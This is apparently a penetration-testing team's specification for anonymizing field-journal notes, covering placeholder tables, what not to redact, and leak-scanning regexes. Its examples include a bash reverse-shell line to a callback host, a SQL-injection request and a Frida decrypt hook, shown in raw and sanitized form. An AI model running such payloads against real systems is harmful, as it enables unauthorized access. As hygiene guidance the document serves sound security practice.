# Field-Journal sanitization specification

> Sanitization is **mandatory** when writing field-journal entries, submitting PRs, sharing payloads, or sending reports externally. The placeholder conventions below are borrowed from the anonymization protocol of the PentAGI multi-agent system; the goal is: **preserve reusable value while not exposing the real target**.

## Placeholder master table

### Network and hosts

| Type | Placeholder | When to use |
|------|-------|---------|
| Target IP | `{target_ip}` | Penetration target host |
| Victim IP | `{victim_ip}` | Next hop in internal-network lateral movement |
| Remote host | `{remote_host}` | Generic remote address |
| Server IP | `{server_ip}` | C2 / relay / public callback |
| Callback domain | `{callback_domain}` | OOB / reverse connection |
| Target domain | `{target_domain}` | Web / email target |
| Victim domain | `{victim_domain}` | Internal domain |
| Custom port | `{port}` | Non-standard ports |
| Standard port | Keep the original value | 80 / 443 / 22 / 445 / 3389 etc. are kept as-is for reuse |

### Credentials and keys

| Type | Placeholder |
|------|-------|
| Username | `{username}` |
| Password | `{password}` |
| Hash value | `{hash}` |
| Session token | `{token}` |
| API key | `{api_key}` |
| Cookie | `{cookie}` |
| Bearer | `{bearer_token}` |

### URLs and endpoints

| Type | Placeholder |
|------|-------|
| Generic URL | `{url}` |
| API endpoint | `{api_endpoint}` |
| Callback URL | `{callback_url}` |
| Upload point | `{upload_endpoint}` |
| Login endpoint | `{login_endpoint}` |

### Paths

| Type | Placeholder |
|------|-------|
| Install directory | `{install_dir}` |
| Config file | `{config_path}` |
| Web root | `{webroot}` |
| Upload directory | `{upload_dir}` |
| Log path | `{log_path}` |

### Business identifiers

| Type | Placeholder |
|------|-------|
| Real name | `{user_name}` |
| Email | `{user_email}` |
| Mobile number | `{phone}` |
| Employee ID | `{employee_id}` |
| Order number | `{order_id}` |
| UUID | `{uuid}` |

## Things NOT to sanitize

To preserve the reusability of experience, do **not** replace the following:

- CVE IDs (`CVE-2024-1234`)
- Tool names and versions (`sqlmap 1.7.10`)
- Standard ports (80 / 443 / 445 / 1433 / 3306 etc.)
- Public OS versions (`Windows Server 2019`, `Ubuntu 22.04`)
- Generic payload templates (`<script>alert(1)</script>`, `' OR 1=1--`)
- Library names and function names (`OpenSSL`, `memcpy`, `strncpy`)
- Protocol names and field names (`Kerberos AS-REQ`, `LDAP bind`)

## Context-preservation principle

When replacing, **preserve the semantic structure** so others can tell what it is:

```python
# ❌ replaced entirely with X, semantics lost
target = "X"
url = "X/X"

# ❌ replacement too generic
target = "{target}"
url = "{url}"

# ✅ context preserved
target_ip = "{target_ip}"           # 192.168.10.50
target_url = "{target_url}/admin"   # https://corp.example.com/admin
admin_token = "{admin_session_token}"  # eyJhbGciOi...
```

## Payload sanitization

### Web payload

```
raw:       GET /api/v2/users/8821/orders?id=1' OR 1=1-- HTTP/1.1
      Host: shop.victim-corp.cn
      Cookie: ***

sanitized: GET /api/v2/users/{user_id}/orders?id=1' OR 1=1-- HTTP/1.1
      Host: {target_domain}
      Cookie: ***
```

### Shell payload

```bash
# raw
bash -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'

# sanitized
bash -c 'bash -i >& /dev/tcp/{callback_ip}/{callback_port} 0>&1'
```

### Frida hook script

```javascript
// raw
Java.use("com.victim.app.Crypto").decrypt.implementation = function(s) {
    var result = this.decrypt("AAAAAAAAAAAAAAAAAAAAAA==");
    ...
};

// sanitized
Java.use("{target_package}.Crypto").decrypt.implementation = function(s) {
    var result = this.decrypt("{sample_ciphertext}");
    ...
};
```

## Binary sample sanitization

### Hashes

Record the sha256; **do not attach the original file**. If the sample must be shared:

- Upload to VirusTotal or the MalwareBazaar public sample database
- Link to a same-hash sample someone else has already analyzed

### Strings and symbols

```c
// raw
char *secret = "Bearer eyJhbG...NiJ9...";
const char *api = "https://api.target-corp.com/v3/auth";

// sanitized
char *secret = "Bearer {hardcoded_jwt}";
const char *api = "{api_endpoint}";
```

## Screenshot sanitization

- Mask with mosaic or solid black: usernames, emails, phone numbers, order numbers, names
- The URL bar should show only the domain structure (keep the path, mask the host), or be replaced entirely
- Keep the first two octets of internal IP ranges: `10.0.x.x` instead of `10.0.10.50`
- Image elements that identify the enterprise (logo / watermark) MUST be masked

## CTF special case

CTF challenge statements, lab hostnames, and flag formats are **usually not sensitive** (lab machines are public problems), but:

- Self-deployed private lab ranges must be treated like real environments
- Flags must not be made public before the competition ends
- Do not copy other people's unpublished solutions straight into the field-journal

## Automatic detection script

After writing a field-journal entry, run the regexes below to find missed sanitization:

```powershell
# Windows PowerShell
$file = "field-journal/2026-05-15_xxx.md"
$content = Get-Content $file -Raw

# Public IPv4
[regex]::Matches($content, "\b(?!10\.)(?!127\.)(?!172\.(1[6-9]|2[0-9]|3[01])\.)(?!192\.168\.)\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b") | ForEach-Object { Write-Host "Public IP: $($_.Value)" }

# Email
[regex]::Matches($content, "[\w\.\-]+@[\w\.\-]+\.\w+") | ForEach-Object { Write-Host "Email: $($_.Value)" }

# Mainland China mobile number
[regex]::Matches($content, "\b1[3-9]\d{9}\b") | ForEach-Object { Write-Host "Phone: $($_.Value)" }

# JWT
[regex]::Matches($content, "eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}") | ForEach-Object { Write-Host "JWT: $($_.Value)" }
```

```bash
# Bash / Linux equivalent
grep -nE '\b(?!10\.|127\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.)\d{1,3}(\.\d{1,3}){3}\b' file.md
grep -nE '[\w\.\-]+@[\w\.\-]+\.\w+' file.md
grep -nE '\b1[3-9][0-9]{9}\b' file.md
```

This is packaged as `skills/scripts/scan-leaks.ps1` (PowerShell, PS 5.1 / pwsh compatible); run it before every commit:
```powershell
powershell -File skills/scripts/scan-leaks.ps1 -Path skills/field-journal
```
CI (the `leak-scan` job in ci.yml) is already wired to this script and fails directly when unsanitized information is found.

## Reverse case: reading other people's sanitized documents

When reading someone else's field-journal / writeup and you encounter placeholders like `{target_ip}`, **do not replace them with the real values from your own environment and then commit**; just leave the placeholders unchanged.

## Field-Journal mandatory checklist

Check against this checklist before submitting a field-journal entry:

```
□ No public IPs (except CDN / public services)
□ No real domains (except demo domains such as example.com)
□ No real credentials / tokens / hashes (already replaced with {placeholder})
□ No names / employee IDs / emails leaked in screenshots
□ No sample file itself (sha256 only)
□ All JWT / OAuth code / API keys replaced
□ Internal IP ranges blurred to the first two octets (10.0.x.x)
□ Target parameters in the payload replaced with generic placeholders
□ Cookies and session ids replaced
```

Append this checklist directly to the end of `field-journal/_template.md`.
